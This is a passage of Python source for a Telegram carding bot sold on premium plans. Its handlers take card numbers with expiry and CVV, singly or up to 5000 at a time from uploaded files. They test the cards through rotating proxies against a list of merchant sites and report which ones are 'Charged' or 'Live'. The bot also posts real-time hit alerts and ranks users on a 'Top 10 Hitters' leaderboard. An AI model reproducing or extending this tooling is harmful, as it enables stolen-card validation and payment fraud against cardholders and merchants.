                await event.reply(premium_emoji("❌ No proxies provided."), parse_mode='html')
            else:
                current = load_proxies()
                added = 0
                for p in proxies:
                    if p not in current:
                        with open(PROXY_FILE, 'a') as f:
                            f.write(f"{p}\n")
                        added += 1
                await event.reply(premium_emoji(f"✅ Added {added} new proxies."), parse_mode='html')
            del admin_actions[user_id]
        
        elif action == 'rmproxy':
            proxy = text.strip()
            proxies = load_proxies()
            if proxy not in proxies:
                await event.reply(premium_emoji(f"❌ Proxy not found."), parse_mode='html')
            else:
                new_proxies = [p for p in proxies if p != proxy]
                save_proxies(new_proxies)
                await event.reply(premium_emoji(f"✅ Proxy removed."), parse_mode='html')
            del admin_actions[user_id]
        
        elif action == 'lastcheck':
            if not text.isdigit():
                await event.reply(premium_emoji("❌ Invalid user ID."), parse_mode='html')
                return
            uid = int(text)
            user_file = f"user_{uid}.json"
            if not os.path.exists(user_file):
                await event.reply(premium_emoji(f"❌ User {uid} not found."), parse_mode='html')
            else:
                with open(user_file, 'r') as f:
                    data = json.load(f)
                last = data.get('last_check_date', 'Never')
                await event.reply(premium_emoji(f"🕒 User {uid} last checked on: {last}"), parse_mode='html')
            del admin_actions[user_id]
        
        elif action == 'setplan':
            parts = text.split()
            if len(parts) != 2:
                await event.reply(premium_emoji("❌ Usage: <code>user_id plan</code>"), parse_mode='html')
                return
            uid, plan = parts
            if not uid.isdigit():
                await event.reply(premium_emoji("❌ Invalid user ID."), parse_mode='html')
                return
            if plan not in PLANS:
                await event.reply(premium_emoji(f"❌ Invalid plan. Available: {', '.join(PLANS.keys())}"), parse_mode='html')
                return
            user_file = f"user_{uid}.json"
            if not os.path.exists(user_file):
                await event.reply(premium_emoji(f"❌ User {uid} not found."), parse_mode='html')
            else:
                with open(user_file, 'r') as f:
                    data = json.load(f)
                data['plan'] = plan
                data['plan_expiry'] = (datetime.now() + timedelta(days=PLANS[plan]['duration_days'])).isoformat()
                with open(user_file, 'w') as f:
                    json.dump(data, f, indent=2)
                premium_users = load_premium_users()
                if plan != 'free' and uid not in premium_users:
                    with open(PREMIUM_FILE, 'a') as f:
                        f.write(f"{uid}\n")
                elif plan == 'free' and uid in premium_users:
                    new_premium = [u for u in premium_users if u != uid]
                    with open(PREMIUM_FILE, 'w') as f:
                        for u in new_premium:
                            f.write(f"{u}\n")
                await event.reply(premium_emoji(f"✅ User {uid} plan set to {plan}."), parse_mode='html')
            del admin_actions[user_id]
        
        elif action == 'deleteuser':
            if not text.isdigit():
                await event.reply(premium_emoji("❌ Invalid user ID."), parse_mode='html')
                return
            uid = int(text)
            user_file = f"user_{uid}.json"
            if not os.path.exists(user_file):
                await event.reply(premium_emoji(f"❌ User {uid} not found."), parse_mode='html')
            else:
                os.remove(user_file)
                premium_users = load_premium_users()
                if str(uid) in premium_users:
                    new_premium = [u for u in premium_users if u != str(uid)]
                    with open(PREMIUM_FILE, 'w') as f:
                        for u in new_premium:
                            f.write(f"{u}\n")
                await event.reply(premium_emoji(f"✅ User {uid} deleted."), parse_mode='html')
            del admin_actions[user_id]
        
        elif action == 'banuser':
            if not text.isdigit():
                await event.reply(premium_emoji("❌ Invalid user ID."), parse_mode='html')
                return
            target = text
            banned = get_file_lines(BANNED_FILE)
            if target in banned:
                await event.reply(premium_emoji(f"⚠️ User {target} already banned."), parse_mode='html')
            else:
                with open(BANNED_FILE, 'a') as f:
                    f.write(f"{target}\n")
                await event.reply(premium_emoji(f"✅ User {target} banned."), parse_mode='html')
            del admin_actions[user_id]
        
        elif action == 'unbanuser':
            if not text.isdigit():
                await event.reply(premium_emoji("❌ Invalid user ID."), parse_mode='html')
                return
            target = text
            banned = get_file_lines(BANNED_FILE)
            if target not in banned:
                await event.reply(premium_emoji(f"⚠️ User {target} not banned."), parse_mode='html')
            else:
                new_banned = [u for u in banned if u != target]
                with open(BANNED_FILE, 'w') as f:
                    for u in new_banned:
                        f.write(f"{u}\n")
                await event.reply(premium_emoji(f"✅ User {target} unbanned."), parse_mode='html')
            del admin_actions[user_id]
        
        elif action == 'addapi':
            if not text.startswith('http'):
                await event.reply(premium_emoji("❌ Invalid API URL."), parse_mode='html')
                return
            CHECKER_API_URLS.append(text)
            await event.reply(premium_emoji(f"✅ API added: {text}"), parse_mode='html')
            del admin_actions[user_id]
        
        elif action == 'removeapi':
            if not text.isdigit():
                await event.reply(premium_emoji("❌ Invalid API index."), parse_mode='html')
                return
            idx = int(text) - 1
            if 0 <= idx < len(CHECKER_API_URLS):
                removed = CHECKER_API_URLS.pop(idx)
                await event.reply(premium_emoji(f"✅ API removed: {removed}"), parse_mode='html')
            else:
                await event.reply(premium_emoji("❌ API index out of range."), parse_mode='html')
            del admin_actions[user_id]

@bot.on(events.NewMessage(pattern='/feedback'))
async def feedback_command(event):
    user_id = event.sender_id
    if is_banned(user_id):
        await event.reply(premium_emoji("🚫 You are banned."), parse_mode='html')
        return
    args = event.message.text.split(' ', 1)
    if len(args) < 2:
        await event.reply(premium_emoji("❌ Usage: <code>/feedback your message</code>"), parse_mode='html')
        return
    msg = args[1].strip()
    try:
        sender = await event.get_sender()
        username = f"@{sender.username}" if sender.username else f"ID: {user_id}"
    except:
        username = f"ID: {user_id}"
    
    feedback_text = f"""📩 <b>New Feedback</b>
    
👤 User: {username}
📝 Message: {msg}"""
    
    for admin_id in ADMIN_IDS:
        try:
            await bot.send_message(admin_id, premium_emoji(feedback_text), parse_mode='html')
        except:
            pass
    await event.reply(premium_emoji("✅ Feedback sent to admins. Thank you!"), parse_mode='html')

@bot.on(events.NewMessage(pattern='/leaderboard'))
@bot.on(events.NewMessage(pattern='/lb'))
async def leaderboard_command(event):
    user_id = event.sender_id
    if is_banned(user_id):
        await event.reply(premium_emoji("🚫 You are banned."), parse_mode='html')
        return
    top = await get_leaderboard()
    if not top:
        await event.reply(premium_emoji("No users yet."), parse_mode='html')
        return
    text = "✨━━━━━━━━━━━━━━━━━✨\n"
    text += "🏆 𝗧𝗢𝗣 𝟭𝟬 𝗨𝗦𝗘𝗥𝗦\n"
    text += "✨━━━━━━━━━━━━━━━━━✨\n\n"
    medals = ["🥇", "🥈", "🥉"]
    for i, (uid, username, checks, hits, premium, plan) in enumerate(top, 1):
        medal = medals[i-1] if i <= 3 else f"{i}."
        text += f"{medal} <code>{username}</code> {premium}\n"
        text += f"   📊 Checks: {checks} | 💥 Hits: {hits}\n"
        text += f"   📋 Plan: {plan}\n\n"
    await event.reply(premium_emoji(text), parse_mode='html')

@bot.on(events.NewMessage(pattern='/support'))
async def support_command(event):
    user_id = event.sender_id
    if is_banned(user_id):
        await event.reply(premium_emoji("🚫 You are banned."), parse_mode='html')
        return
    text = "✨━━━━━━━━━━━━━━━━━✨\n"
    text += "💠 𝗦𝗨𝗣𝗣𝗢𝗥𝗧 𝗖𝗢𝗡𝗧𝗔𝗖𝗧𝗦\n"
    text += "✨━━━━━━━━━━━━━━━━━✨\n\n"
    for contact in SUPPORT_CONTACTS:
        text += f"• {contact}\n"
    text += "\nFeel free to contact us for any issues."
    await event.reply(premium_emoji(text), parse_mode='html')

@bot.on(events.NewMessage(pattern='/admin'))
async def admin_command(event):
    user_id = event.sender_id
    if not is_admin(user_id):
        await event.reply(premium_emoji("❌ Admin only."), parse_mode='html')
        return
    admin_state[user_id] = {'page': 1}
    await event.reply(
        premium_emoji("👑 <b>Admin Panel - Page 1</b>"),
        buttons=get_admin_keyboard(1),
        parse_mode='html'
    )

@bot.on(events.NewMessage(pattern='/codes'))
async def codes_command(event):
    user_id = event.sender_id
    if not is_admin(user_id):
        await event.reply(premium_emoji("❌ Admin only."), parse_mode='html')
        return
    codes = load_codes()
    if not codes:
        text = "📋 No codes generated yet."
    else:
        text = "📋 <b>Generated Codes</b>\n\n"
        for code, info in list(codes.items())[:50]:
            used = "✅ Used" if info['used'] else "❌ Unused"
            by = f" by {info['used_by']}" if info['used'] else ""
            text += f"• <code>{code}</code> - {info['plan']} - {used}{by}\n"
        if len(codes) > 50:
            text += f"\n... and {len(codes)-50} more."
    await event.reply(premium_emoji(text), parse_mode='html')

@bot.on(events.NewMessage(pattern='/sysstats'))
async def sysstats_command(event):
    user_id = event.sender_id
    if not is_admin(user_id):
        await event.reply(premium_emoji("❌ Admin only."), parse_mode='html')
        return
    user_files = [f for f in os.listdir('.') if f.startswith('user_') and f.endswith('.json')]
    total_users = len(user_files)
    total_checks = 0
    total_hits = 0
    for fname in user_files:
        with open(fname, 'r') as f:
            data = json.load(f)
            total_checks += data.get('total_checks', 0)
            total_hits += data.get('successful_checks', 0)
    sites_count = len(load_sites())
    proxies_count = len(load_proxies())
    premium_count = len(load_premium_users())
    text = f"""📊 <b>System Statistics</b>

👥 Total Users: {total_users}
⭐ Premium Users: {premium_count}
💳 Total Checks: {total_checks}
💥 Total Hits: {total_hits}
🌐 Sites: {sites_count}
🔌 Proxies: {proxies_count}
🔄 Uptime: Bot is running"""
    await event.reply(premium_emoji(text), parse_mode='html')

@bot.on(events.NewMessage(pattern='/help'))
async def help_command(event):
    user_id = event.sender_id
    if is_banned(user_id):
        await event.reply(premium_emoji("🚫 You are banned."), parse_mode='html')
        return
    if is_maintenance() and not is_admin(user_id):
        await event.reply(premium_emoji("🔧 Maintenance mode."), parse_mode='html')
        return
    if not is_premium(user_id):
        await event.reply(premium_emoji("❌ <b>Access Denied</b>\n\nOnly premium users can use this bot."), parse_mode='html')
        return
    help_text = """✨━━━━━━━━━━━━━━━━━✨
💠 𝗣𝗥𝗘𝗠𝗜𝗨𝗠 𝗖𝗢𝗠𝗠𝗔𝗡𝗗𝗦
✨━━━━━━━━━━━━━━━━━✨

📋 𝗨𝗦𝗘𝗥 𝗖𝗢𝗠𝗠𝗔𝗡𝗗𝗦
├ <code>/start</code> - Show main menu
├ <code>/help</code> - Show this help
├ <code>/profile</code> - View your profile
├ <code>/mysites</code> - View your sites
├ <code>/redeem &lt;code&gt;</code> - Activate a premium code
├ <code>/apistatus</code> - Check API health
├ <code>/leaderboard</code> - View top users
├ <code>/feedback &lt;msg&gt;</code> - Send feedback
└ <code>/support</code> - Contact support

🌐 𝗦𝗜𝗧𝗘 𝗠𝗔𝗡𝗔𝗚𝗘𝗠𝗘𝗡𝗧
├ <code>/site domain [proxy]</code> - Add a site
├ <code>/sitecheck</code> - Check all sites & remove dead
└ <code>/rmsite url</code> - Remove a specific site

💳 𝗖𝗔𝗥𝗗 𝗖𝗛𝗘𝗖𝗞𝗜𝗡𝗚
├ <code>/cc cc|mm|yy|cvv [proxy]</code> - Check single card
├ <code>/chk [proxy]</code> - Mass check (reply to .txt file)
└ <code>/mcancel</code> - Cancel mass check

🔌 𝗣𝗥𝗢𝗫𝗬 𝗠𝗔𝗡𝗔𝗚𝗘𝗠𝗘𝗡𝗧
├ <code>/proxy</code> - Check all proxies & remove dead
├ <code>/addproxy</code> - Add proxies (one per line)
├ <code>/chkproxy proxy</code> - Check single proxy
├ <code>/rmproxy proxy</code> - Remove single proxy
├ <code>/rmproxyindex 1,2,3</code> - Remove by index
├ <code>/clearproxy</code> - Remove all proxies
└ <code>/getproxy</code> - Get all proxies

📝 𝗙𝗢𝗥𝗠𝗔𝗧𝗦
├ CC: <code>card|mm|yyyy|cvv</code>
└ Proxy: <code>ip:port</code> or <code>ip:port:user:pass</code>
✨━━━━━━━━━━━━━━━━━✨"""
    if is_admin(user_id):
        help_text += """

👑 𝗔𝗗𝗠𝗜𝗡 𝗖𝗢𝗠𝗠𝗔𝗡𝗗𝗦
├ <code>/admin</code> - Open admin panel
├ <code>/broadcast &lt;msg&gt;</code> - Broadcast to all users
├ <code>/users</code> - List all users
├ <code>/userinfo &lt;id&gt;</code> - Get user info
├ <code>/resetstats &lt;id&gt;</code> - Reset user stats
├ <code>/addsite &lt;url&gt;</code> - Add site
├ <code>/rmsite &lt;url&gt;</code> - Remove site
├ <code>/addproxy</code> (reply) - Add proxies
├ <code>/rmproxy &lt;proxy&gt;</code> - Remove proxy
├ <code>/codes</code> - View generated codes
└ <code>/sysstats</code> - System statistics"""
    await event.reply(premium_emoji(help_text), buttons=get_commands_keyboard(), parse_mode='html')

@bot.on(events.NewMessage(pattern='/profile'))
async def profile_command(event):
    user_id = event.sender_id
    if is_banned(user_id):
        await event.reply(premium_emoji("🚫 You are banned."), parse_mode='html')
        return
    if is_maintenance() and not is_admin(user_id):
        await event.reply(premium_emoji("🔧 Maintenance mode."), parse_mode='html')
        return
    if not is_premium(user_id):
        await event.reply(premium_emoji("❌ <b>Access Denied</b>\n\nOnly premium users can use this bot."), parse_mode='html')
        return
    user_file = f"user_{user_id}.json"
    user_data = {}
    if os.path.exists(user_file):
        with open(user_file, 'r', encoding='utf-8') as f:
            user_data = json.load(f)
    try:
        sender = await event.get_sender()
        username = sender.username if sender.username else f"user_{user_id}"
        first_name = sender.first_name if sender.first_name else "User"
    except:
        username = f"user_{user_id}"
        first_name = "User"
    total_checks = user_data.get('total_checks', 0)
    successful_checks = user_data.get('successful_checks', 0)
    registered_at = user_data.get('registered_at', datetime.now().isoformat())[:10]
    plan = get_user_plan(user_id)
    expiry = user_data.get('plan_expiry', '')
    expiry_display = expiry[:10] if expiry else 'N/A'
    daily_checks = user_data.get('daily_checks', 0)
    if is_premium(user_id):
        premium_status = "✅ Yes"
    else:
        premium_status = "❌ No"
    text = f"""✨━━━━━━━━━━━━━━━━━✨
💠 𝗣𝗥𝗢𝗙𝗜𝗟𝗘
✨━━━━━━━━━━━━━━━━━✨

🆔 User ID: <code>{user_id}</code>
👤 Name: {first_name}
📝 Username: @{username}
📊 Total Checks: {total_checks}
💥 Hits: {successful_checks}
🌐 Sites Added: {len(load_sites())}
⭐ Premium: {premium_status}
📋 Plan: {plan}
⏳ Expiry: {expiry_display}
📈 Daily Checks: {daily_checks} (unlimited)
📅 Registered: {registered_at}
✨━━━━━━━━━━━━━━━━━✨"""
    await event.reply(premium_emoji(text), buttons=get_commands_keyboard(), parse_mode='html')

@bot.on(events.NewMessage(pattern='/leaderboard'))
async def leaderboard_command(event):
    user_id = event.sender_id
    if is_banned(user_id):
        await event.reply(premium_emoji("🚫 You are banned."), parse_mode='html')
        return
    if is_maintenance() and not is_admin(user_id):
        await event.reply(premium_emoji("🔧 Maintenance mode."), parse_mode='html')
        return
    if not is_premium(user_id):
        await event.reply(premium_emoji("❌ <b>Access Denied</b>\n\nOnly premium users can use this bot."), parse_mode='html')
        return

    user_files = [f for f in os.listdir('.') if f.startswith('user_') and f.endswith('.json')]
    all_stats = []
    
    for fname in user_files:
        try:
            with open(fname, 'r', encoding='utf-8') as f:
                data = json.load(f)
                hits = data.get('successful_checks', 0)
                username = data.get('username', 'Unknown')
                uid = data.get('user_id', 'N/A')
                if hits > 0:
                    all_stats.append({'username': username, 'hits': hits, 'uid': uid})
        except:
            continue
            
    # Sort by hits descending
    all_stats.sort(key=lambda x: x['hits'], reverse=True)
    top_10 = all_stats[:10]
    
    if not top_10:
        await event.reply(premium_emoji("🏆 <b>Leaderboard</b>\n\nNo hits recorded yet!"), parse_mode='html')
        return
        
    text = "🏆 <b>TOP 10 HITTERS</b> 🏆\n"
    text += "━━━━━━━━━━━━━━━━━\n"
    
    medals = ["🥇", "🥈", "🥉", "4️⃣", "5️⃣", "6️⃣", "7️⃣", "8️⃣", "9️⃣", "🔟"]
    
    for i, user in enumerate(top_10):
        medal = medals[i] if i < len(medals) else "🔹"
        username = user['username']
        if username == 'Unknown':
            username = f"ID:{user['uid']}"
        else:
            username = f"@{username}"
        text += f"{medal} {username} — <b>{user['hits']} Hits</b>\n"
        
    text += "━━━━━━━━━━━━━━━━━\n"
    text += "🔥 <i>Keep hitting to reach the top!</i>"
    
    await event.reply(premium_emoji(text), buttons=get_commands_keyboard(), parse_mode='html')

@bot.on(events.NewMessage(pattern='/mysites'))
async def mysites_command(event):
    user_id = event.sender_id
    if is_banned(user_id):
        await event.reply(premium_emoji("🚫 You are banned."), parse_mode='html')
        return
    if is_maintenance() and not is_admin(user_id):
        await event.reply(premium_emoji("🔧 Maintenance mode."), parse_mode='html')
        return
    if not is_premium(user_id):
        await event.reply(premium_emoji("❌ <b>Access Denied</b>\n\nOnly premium users can use this bot."), parse_mode='html')
        return
    sites = load_sites()
    if not sites:
        await event.reply(premium_emoji("❌ No sites found."), parse_mode='html')
        return
    sites_text = '\n'.join([f"• {site}" for site in sites])
    if len(sites_text) > 4000:
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        filename = f"sites_{user_id}_{timestamp}.txt"
        async with aiofiles.open(filename, 'w') as f:
            await f.write('\n'.join(sites))
        await event.reply(premium_emoji(f"📋 <b>Your sites ({len(sites)}):</b>"), file=filename, parse_mode='html')
        try:
            os.remove(filename)
        except:
            pass
    else:
        await event.reply(premium_emoji(f"📋 <b>Your sites:</b>\n\n{sites_text}"), buttons=get_commands_keyboard(), parse_mode='html')

@bot.on(events.NewMessage(pattern=r'^/site\s+'))
async def add_site_command(event):
    user_id = event.sender_id
    if is_banned(user_id):
        await event.reply(premium_emoji("🚫 You are banned."), parse_mode='html')
        return
    if is_maintenance() and not is_admin(user_id):
        await event.reply(premium_emoji("🔧 Maintenance mode."), parse_mode='html')
        return
    if not is_premium(user_id):
        await event.reply(premium_emoji("❌ <b>Access Denied</b>"), parse_mode='html')
        return
    args = event.message.text.split(' ', 1)
    if len(args) < 2:
        await event.reply(premium_emoji("❌ Usage: <code>/site https://domain.com</code>"), parse_mode='html')
        return
    site = args[1].strip().replace('https://','').replace('http://','').rstrip('/')
    proxies = load_proxies()
    if not proxies:
        await event.reply(premium_emoji("❌ No proxies available to test site."), parse_mode='html')
        return
    status_msg = await event.reply(premium_emoji(f"🔄 Testing site: {site}..."), parse_mode='html')
    proxy = random.choice(proxies)
    result = await test_site(site, proxy)
    if result['status'] == 'alive':
        current_sites = load_sites()
        if site not in current_sites:
            async with aiofiles.open(SITES_FILE, 'a') as f:
                await f.write(f"{site}\n")
            await status_msg.edit(premium_emoji(f"✅ <b>Site added successfully!</b>\n\n{site}"), parse_mode='html')
        else:
            await status_msg.edit(premium_emoji(f"⚠️ <b>Site already exists:</b> {site}"), parse_mode='html')
    else:
        await status_msg.edit(premium_emoji(f"❌ <b>Could not add site!</b>\n\nSite appears to be dead or unreachable."), parse_mode='html')

@bot.on(events.NewMessage(pattern='/addsitefile'))
async def add_site_file_command(event):
    user_id = event.sender_id
    if is_banned(user_id):
        await event.reply(premium_emoji("🚫 You are banned."), parse_mode='html')
        return
    if is_maintenance() and not is_admin(user_id):
        await event.reply(premium_emoji("🔧 Maintenance mode."), parse_mode='html')
        return
    if not is_premium(user_id):
        await event.reply(premium_emoji("❌ <b>Access Denied</b>"), parse_mode='html')
        return
    if not event.reply_to_msg_id:
        await event.reply(premium_emoji("❌ Please reply to a .txt file containing sites."), parse_mode='html')
        return
    reply_msg = await event.get_reply_message()
    if not reply_msg.file or not reply_msg.file.name.endswith('.txt'):
        await event.reply(premium_emoji("❌ Please reply to a .txt file."), parse_mode='html')
        return
    
    status_msg = await event.reply(premium_emoji("🔄 Processing sites file..."), parse_mode='html')
    file_path = await reply_msg.download_media()
    async with aiofiles.open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
        content = await f.read()
    os.remove(file_path)
    
    lines = content.split('\n')
    new_sites = []
    current_sites = load_sites()
    for line in lines:
        site = line.strip().replace('https://','').replace('http://','').rstrip('/')
        if site and site not in current_sites and site not in new_sites:
            new_sites.append(site)
            
    if not new_sites:
        await status_msg.edit(premium_emoji("⚠️ No new sites found in file."), parse_mode='html')
        return
        
    async with aiofiles.open(SITES_FILE, 'a') as f:
        for site in new_sites:
            await f.write(f"{site}\n")
            
    await status_msg.edit(premium_emoji(f"✅ <b>Successfully added {len(new_sites)} sites!</b>"), parse_mode='html')

@bot.on(events.NewMessage(pattern=r'^/rmsite\s+'))
async def remove_site_command(event):
    user_id = event.sender_id
    if is_banned(user_id):
        await event.reply(premium_emoji("🚫 You are banned."), parse_mode='html')
        return
    if is_maintenance() and not is_admin(user_id):
        await event.reply(premium_emoji("🔧 Maintenance mode."), parse_mode='html')
        return
    if not is_premium(user_id):
        await event.reply(premium_emoji("❌ <b>Access Denied</b>"), parse_mode='html')
        return
    args = event.message.text.split(' ', 1)
    if len(args) < 2:
        await event.reply(premium_emoji("❌ Usage: <code>/rmsite https://domain.com</code>"), parse_mode='html')
        return
    url_to_remove = args[1].strip()
    current_sites = load_sites()
    if url_to_remove not in current_sites:
        await event.reply(premium_emoji(f"❌ Site not found: {url_to_remove}"), parse_mode='html')
        return
    new_sites = [site for site in current_sites if site != url_to_remove]
    save_sites(new_sites)
    await event.reply(premium_emoji(f"✅ <b>Site removed successfully!</b>\n\n{url_to_remove}"), parse_mode='html')

@bot.on(events.NewMessage(pattern='/sitecheck'))
async def site_check_command(event):
    user_id = event.sender_id
    if is_banned(user_id):
        await event.reply(premium_emoji("🚫 You are banned."), parse_mode='html')
        return
    if is_maintenance() and not is_admin(user_id):
        await event.reply(premium_emoji("🔧 Maintenance mode."), parse_mode='html')
        return
    if not is_premium(user_id):
        await event.reply(premium_emoji("❌ <b>Access Denied</b>"), parse_mode='html')
        return
    sites = load_sites()
    if not sites:
        await event.reply(premium_emoji("❌ No sites to check."), parse_mode='html')
        return
    proxies = load_proxies()
    if not proxies:
        await event.reply(premium_emoji("❌ No proxies available."), parse_mode='html')
        return
    status_msg = await event.reply(premium_emoji(f"🔥 Checking {len(sites)} sites..."), parse_mode='html')
    alive_sites = []
    dead_sites = []
    batch_size = 10
    for i in range(0, len(sites), batch_size):
        batch = sites[i:i + batch_size]
        fresh_proxies = load_proxies()
        if not fresh_proxies:
            fresh_proxies = proxies
        tasks = [test_site(site, random.choice(fresh_proxies)) for site in batch]
        results = await asyncio.gather(*tasks)
        for res in results:
            if res['status'] == 'alive':
                alive_sites.append(res['site'])
            else:
                dead_sites.append(res['site'])
        await status_msg.edit(
            premium_emoji(
                f"🔥 Checking sites...\n\n"
                f"<b>Checked:</b> {len(alive_sites) + len(dead_sites)}/{len(sites)}\n"
                f"<b>Alive:</b> {len(alive_sites)}\n"
                f"<b>Dead:</b> {len(dead_sites)}"
            ),
            parse_mode='html'
        )
    save_sites(alive_sites)
    summary = f"""✅ <b>Site Check Complete!</b>

<b>Total Sites:</b> {len(sites)}
<b>Alive:</b> {len(alive_sites)}
<b>Removed:</b> {len(dead_sites)}

<code>sites.txt</code> has been updated with only working sites."""
    await status_msg.edit(premium_emoji(summary), parse_mode='html')

@bot.on(events.NewMessage(pattern='/mcancel'))
async def cancel_check_command(event):
    user_id = event.sender_id
    if is_banned(user_id):
        await event.reply(premium_emoji("🚫 You are banned."), parse_mode='html')
        return
    canceled = False
    for session_key in list(active_sessions.keys()):
        if session_key.startswith(f"{user_id}_"):
            del active_sessions[session_key]
            canceled = True
    if canceled:
        await event.reply(premium_emoji("✅ <b>Mass check cancelled!</b>"), parse_mode='html')
    else:
        await event.reply(premium_emoji("❌ No mass check in progress"), parse_mode='html')

@bot.on(events.NewMessage(pattern=r'^/cc\s+'))
async def single_cc_check(event):
    user_id = event.sender_id
    if is_banned(user_id):
        await event.reply(premium_emoji("🚫 You are banned."), parse_mode='html')
        return
    if is_maintenance() and not is_admin(user_id):
        await event.reply(premium_emoji("🔧 Maintenance mode."), parse_mode='html')
        return
    if not is_premium(user_id):
        await event.reply(premium_emoji("❌ <b>Access Denied</b>\n\nOnly premium users can use this bot."), parse_mode='html')
        return
    sites = load_sites()
    proxies = load_proxies()
    if not sites:
        await event.reply(premium_emoji("❌ No sites available."), parse_mode='html')
        return
    if not proxies:
        await event.reply(premium_emoji("❌ No proxies available."), parse_mode='html')
        return
    cc_input = event.message.text.split(' ', 1)[1].strip()
    cards = extract_cc(cc_input)
    if not cards:
        await event.reply(premium_emoji("❌ Invalid CC format."), parse_mode='html')
        return
    card = cards[0]
    status_msg = await event.reply(
        premium_emoji(f"<b>⚡ 𝐂𝐡𝐞𝐜𝐤𝐢𝐧𝐠...</b>\n\n"
            f"<blockquote>💳 Card: <code>{card}</code></blockquote>\n"
        ),
        parse_mode='html'
    )
    try:
        result = await check_card_with_retry(card, sites, proxies, max_retries=3)
        increment_user_checks(user_id)
        await save_user_stats(user_id, was_successful=(result['status'] in ['Charged', 'Approved']))
        brand, bin_type, level, bank, country, flag = await get_bin_info(card.split('|')[0])
        
        try:
            sender = await event.get_sender()
            username = sender.username if sender.username else "Unknown"
        except:
            username = "Unknown"
        
        if result['status'] == 'Charged':
            status_emoji = "✅"
            status_text = "𝐂𝐡𝐚𝐫𝐠𝐞𝐝"
        elif result['status'] == 'Approved':
            status_emoji = "🔥"
            status_text = "𝐋𝐢𝐯𝐞"
        else:
            status_emoji = "❌"
            status_text = "𝐃𝐞𝐚𝐝"
        raw_json = json.dumps(result.get('raw_response', {}), indent=2)[:300]
        final_resp = f"""✨━━━━━━━━━━━━━━━━━✨
💠 𝗥𝗘𝗦𝗨𝗟𝗧
✨━━━━━━━━━━━━━━━━━✨

{status_emoji} 𝗦𝘁𝗮𝘁𝘂𝘀: {status_text}
💳 𝗖𝗮𝗿𝗱: <code>{result['card']}</code>
📝 𝗥𝗲𝘀𝗽𝗼𝗻𝘀𝗲: {result['message'][:100]}
🌐 𝗚𝗮𝘁𝗲𝘄𝗮𝘆: {result.get('gateway', 'Unknown')}
💰 𝗔𝗺𝗼𝘂𝗻𝘁: ${result.get('price', '0.00')}

✨━━━━━━━━━━━━━━━━━✨
💠 𝗕𝗜𝗡 𝗜𝗡𝗙𝗢𝗥𝗠𝗔𝗧𝗜𝗢𝗡
✨━━━━━━━━━━━━━━━━━✨
🏦 𝗕𝗿𝗮𝗻𝗱: {brand}
📊 𝗧𝘆𝗽𝗲: {bin_type}
💎 𝗟𝗲𝘃𝗲𝗹: {level}
🏛️ 𝗕𝗮𝗻𝗸: {bank}
🌍 𝗖𝗼𝘂𝗻𝘁𝗿𝘆: {country} {flag}
✨━━━━━━━━━━━━━━━━━✨
📝 Raw Response:
<pre>{raw_json}</pre>
✨━━━━━━━━━━━━━━━━━✨"""
        await status_msg.edit(premium_emoji(final_resp), parse_mode='html')
        if result['status'] in ['Charged', 'Approved']:
            await send_realtime_hit(user_id, result, result['status'], username)
    except Exception as e:
        await status_msg.edit(premium_emoji(f"❌ Error checking card: {e}"), parse_mode='html')

@bot.on(events.NewMessage(pattern='/chk'))
async def mass_check_command(event):
    user_id = event.sender_id
    if is_banned(user_id):
        await event.reply(premium_emoji("🚫 You are banned."), parse_mode='html')
        return
    if is_maintenance() and not is_admin(user_id):
        await event.reply(premium_emoji("🔧 Maintenance mode."), parse_mode='html')
        return
    if not is_premium(user_id):
        await event.reply(premium_emoji("❌ <b>Access Denied</b>\n\nOnly premium users can use this bot."), parse_mode='html')
        return
    if not event.reply_to_msg_id:
        await event.reply(premium_emoji("❌ Please reply to a .txt file."), parse_mode='html')
        return
    reply_msg = await event.get_reply_message()
    if not reply_msg.file or not reply_msg.file.name.endswith('.txt'):
        await event.reply(premium_emoji("❌ Please reply to a .txt file."), parse_mode='html')
        return
    if not load_sites():
        await event.reply(premium_emoji("❌ No sites available."), parse_mode='html')
        return
    if not load_proxies():
        await event.reply(premium_emoji("❌ No proxies available."), parse_mode='html')
        return
    status_msg = await event.reply(premium_emoji("🔄 Processing your file..."), parse_mode='html')
    file_path = await reply_msg.download_media()
    async with aiofiles.open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
        content = await f.read()
    cards = extract_cc(content)
    if not cards:
        await status_msg.edit(premium_emoji("❌ No valid cards found."), parse_mode='html')
        os.remove(file_path)
        return
    if len(cards) > 5000:
        await status_msg.edit(premium_emoji(f"⚠️ Limiting to 5000 cards."), parse_mode='html')
        cards = cards[:5000]
    os.remove(file_path)
    total_cards = len(cards)
    await status_msg.edit(premium_emoji(f"🔄 Starting check for {total_cards} cards..."), parse_mode='html')
    session_key = f"{user_id}_{status_msg.id}"
    active_sessions[session_key] = {'paused': False}
    all_results = {
        'charged': [],
        'approved': [],
        'dead': [],
        'total': total_cards,
        'checked': 0,
        'start_time': time.time()
    }
    
    try:
        sender = await event.get_sender()
        username = sender.username if sender.username else "Unknown"
    except:
        username = "Unknown"
    
    try:
        queue = asyncio.Queue()
        for card in cards:
            queue.put_nowait(card)
        last_update_time = [time.time()]
        async def worker():
            while not queue.empty() and session_key in active_sessions:
                session_state = active_sessions.get(session_key)
                if not session_state:
                    break
                while session_state.get('paused', False):
                    await asyncio.sleep(1)
                    session_state = active_sessions.get(session_key)
                    if not session_state:
                        return
                try:
                    card = queue.get_nowait()
                except asyncio.QueueEmpty:
                    break
                current_sites = load_sites()
                current_proxies = load_proxies()
                if not current_sites or not current_proxies:
                    break
                # Increase retries for mass check to ensure we find a working site
                res = await check_card_with_retry(card, current_sites, current_proxies, max_retries=5)
                all_results['checked'] += 1
                if res['status'] == 'Charged':
                    all_results['charged'].append(res)
                    increment_user_checks(user_id)
                    await save_user_stats(user_id, was_successful=True)
                    await send_realtime_hit(user_id, res, 'Charged', username)
                elif res['status'] == 'Approved':
                    all_results['approved'].append(res)
                    increment_user_checks(user_id)
                    await save_user_stats(user_id, was_successful=True)
                    await send_realtime_hit(user_id, res, 'Approved', username)
                else:
                    all_results['dead'].append(res)
                    increment_user_checks(user_id)
                    await save_user_stats(user_id, was_successful=False)
                queue.task_done()
                now = time.time()
                if now - last_update_time[0] >= 1.0:
                    last_update_time[0] = now
                    if session_key in active_sessions:
                        try:
                            await update_progress(user_id, status_msg.id, all_results, all_results['checked'])
                        except Exception:
                            pass
        workers = [asyncio.create_task(worker()) for _ in range(10)]
        while workers:
            if session_key not in active_sessions:
                for w in workers:
                    if not w.done():
                        w.cancel()
                break
            done, pending = await asyncio.wait(workers, timeout=1.0)
